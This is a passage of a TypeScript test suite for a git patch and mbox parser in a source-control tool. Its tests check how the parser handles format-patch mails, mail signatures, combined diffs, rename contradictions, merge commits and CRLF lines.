    expect(commit![0]).toMatch(/^fix\(source-control\): read mbox series/);
    expect(commit![3]).toEqual(["a.txt +1 -1", "b.txt +1 -0"]);
    // A second commit ending at EOF right after its Notes block has no files and reads as text.
    const trailingNotesOnly = [
      fixture("review6/notes.patch").trimEnd(),
      "",
      "commit 2222222222222222222222222222222222222222",
      "Author: Alice <a@example.com>",
      "Date:   Mon Jan 1 00:00:00 2024 +0000",
      "",
      "    trailing empty commit",
      "",
      "Notes:",
      "    note at EOF",
      "",
    ].join("\n");
    expect(rejected(trailingNotesOnly)).toContain(
      "starts a commit with no files, which the diff view can't show.",
    );
  });

  test("an orphan indented line before the first mail header is ignored without crashing", () => {
    const mail = [
      "From 1111111111111111111111111111111111111111 Mon Sep 17 00:00:00 2001",
      " orphan continuation before any header",
      "From: Alice <a@example.com>",
      "Date: Thu, 19 Nov 2026 20:35:53 -0800",
      "Subject: [PATCH] demo",
      "",
      "---",
      "diff --git a/a.txt b/a.txt",
      "--- a/a.txt",
      "+++ b/a.txt",
      "@@ -1 +1 @@",
      "-old",
      "+new",
      "",
    ].join("\n");
    expect(parsed(mail).commits[0]!.subject).toBe("demo");
  });

  test("9: a --- rule in a format-patch message isn't its separator", () => {
    const [commit] = shown("divider.patch");
    expect(commit![0]).toBe("Document installation");
    expect(commit![3]).toEqual(["a.txt +1 -1", "b.txt +1 -0"]);
    // A patch-like line after a body `---` rule (before the real separator) is still rejected as part of the message.
    const afterRule = fixture("review6/divider.patch").replace("macOS\n", "macOS\nOnly in a: b\n");
    expect(rejected(afterRule)).toContain(
      "reads as part of a patch inside the mail's message, before its --- line.",
    );
  });

  test("a trimmed mail signature counts only before git's version line and never drops patch lines", () => {
    const baseMail = [
      "From 1111111111111111111111111111111111111111 Mon Sep 17 00:00:00 2001",
      "From: Alice <a@example.com>",
      "Date: Thu, 19 Nov 2026 20:35:53 -0800",
      "Subject: [PATCH] demo",
      "",
      "---",
      "diff --git a/a.txt b/a.txt",
      "--- a/a.txt",
      "+++ b/a.txt",
      "@@ -1 +1 @@",
      "-old",
      "+new",
    ];
    expect(readPatchFile([...baseMail, "--", "2.43.0"].join("\n")).ok).toBe(true);
    expect(readPatchFile([...baseMail, "-- ", "2.43.0"].join("\n")).ok).toBe(true);
    expect(readPatchFile([...baseMail, "--", "+b"].join("\n")).ok).toBe(false);
    expect(readPatchFile([...baseMail, "-- ", "+x"].join("\n")).ok).toBe(false);
    expect(readPatchFile([...baseMail, "-- ", "diff --git a/x b/x"].join("\n")).ok).toBe(false);
    expect(readPatchFile([...baseMail, "-- ", "Only in a: b"].join("\n")).ok).toBe(false);
  });

  test("rejects combined diffs (diff --cc, @@@ in diffstat) and deleted+rename contradictions", () => {
    const combinedCc = [
      "diff --cc a.txt",
      "--- a/a.txt",
      "+++ b/a.txt",
      "@@ -1 +1 @@",
      "-a",
      "+b",
    ].join("\n");
    expect(readPatchFile(combinedCc).ok).toBe(false);

    const diffstatCombined = [
      "From 1111111111111111111111111111111111111111 Mon Sep 17 00:00:00 2001",
      "From: Alice <a@example.com>",
      "Date: Thu, 19 Nov 2026 20:35:53 -0800",
      "Subject: [PATCH] demo",
      "",
      "---",
      "@@@ -1,1 -1,1 +1,1 @@@",
      "diff --git a/a.txt b/a.txt",
      "--- a/a.txt",
      "+++ b/a.txt",
      "@@ -1 +1 @@",
      "-a",
      "+b",
    ].join("\n");
    expect(readPatchFile(diffstatCombined).ok).toBe(false);

    const deletedRename = [
      "diff --git a/a.txt b/b.txt",
      "deleted file mode 100644",
      "rename from a.txt",
      "rename to b.txt",
    ].join("\n");
    expect(readPatchFile(deletedRename).ok).toBe(false);
  });

  test("rejects @@@ among diffstat lines and new+rename contradictions", () => {
    const statCombined = [
      "From 1111111111111111111111111111111111111111 Mon Sep 17 00:00:00 2001",
      "From: Alice <a@example.com>",
      "Date: Thu, 19 Nov 2026 20:35:53 -0800",
      "Subject: [PATCH] demo",
      "",
      "---",
      " a.txt | 2 +-",
      "@@@ -1 -1 +1 @@@",
      " 1 file changed, 1 insertion(+), 1 deletion(-)",
      "",
      "diff --git a/a.txt b/a.txt",
      "--- a/a.txt",
      "+++ b/a.txt",
      "@@ -1 +1 @@",
      "-a",
      "+b",
    ].join("\n");
    expect(readPatchFile(statCombined).ok).toBe(false);

    const newRename = [
      "diff --git a/a.txt b/b.txt",
      "new file mode 100644",
      "rename from a.txt",
      "rename to b.txt",
    ].join("\n");
    expect(readPatchFile(newRename).ok).toBe(false);
  });

  test("allows clean merge commits without diff --git in git log -p", () => {
    const logWithMerge = [
      "commit 2222222222222222222222222222222222222222",
      "Merge: 1111111 3333333",
      "Author: Alice <a@example.com>",
      "Date:   Mon Jan 1 00:00:00 2024 +0000",
      "",
      "    Merge branch 'feature'",
      "",
      "commit 1111111111111111111111111111111111111111",
      "Author: Alice <a@example.com>",
      "Date:   Mon Jan 1 00:00:00 2024 +0000",
      "",
      "    feat: add file",
      "",
      "diff --git a/a.txt b/a.txt",
      "--- a/a.txt",
      "+++ b/a.txt",
      "@@ -1 +1 @@",
      "-old",
      "+new",
    ].join("\n");
    const result = parsed(logWithMerge);
    expect(result.commits).toHaveLength(1);
    expect(result.commits[0]!.id).toBe("1111111111111111111111111111111111111111");
    expect(result.files).toBe(1);
  });

  test("handles CRLF \\r-only blank context lines in LF-headed diffs", () => {
    const crlfContext = [
      "diff --git a/Player.cs b/Player.cs",
      "--- a/Player.cs",
      "+++ b/Player.cs",
      "@@ -1,3 +1,3 @@",
      " line1\r",
      "\r",
      "-old\r",
      "+new\r",
    ].join("\n");
    const result = parsed(crlfContext);
    expect(result.files).toBe(1);
    expect(result.commits[0]!.files[0]!.file).toMatchObject({
      path: "Player.cs",
      additions: 1,
      deletions: 1,
    });
  });
});
